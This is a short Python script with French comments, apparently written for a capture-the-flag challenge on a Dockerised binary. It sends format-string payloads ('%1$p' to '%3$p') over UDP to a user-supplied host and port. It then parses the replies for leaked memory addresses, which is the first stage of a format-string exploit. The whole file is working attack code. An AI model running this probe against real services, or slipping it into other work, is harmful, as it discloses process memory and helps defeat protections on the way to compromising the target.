#!/usr/bin/env python3
"""Recherche les positions de format-string utiles sur le binaire Docker."""
import re
import socket
import sys


def query(sock, host, port, payload, timeout=1.0):
    sock.settimeout(0.05)
    while True:
        try:
            sock.recvfrom(4096)
        except socket.timeout:
            break

    sock.settimeout(timeout)
    sock.sendto(payload, (host, port))
    try:
        data, _ = sock.recvfrom(4096)
        return data
    except socket.timeout:
        return None


def main():
    if len(sys.argv) != 3:
        raise SystemExit("Usage: finder.py <host> <port>")

    host = sys.argv[1]
    port = int(sys.argv[2])
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    print("[*] Leaks exposes directement...")
    for position in (1, 2, 3):
        data = query(sock, host, port, f"%{position}$p".encode())
        if data:
            text = data.decode(errors="replace").strip()
            match = re.search(
                rf"LEAK{position}:(0x[0-9a-fA-F]+)",
                text,
            )
            print(text)
            if match:
                print(f"[+] position {position} = {match.group(1)}")


if __name__ == "__main__":
    main()

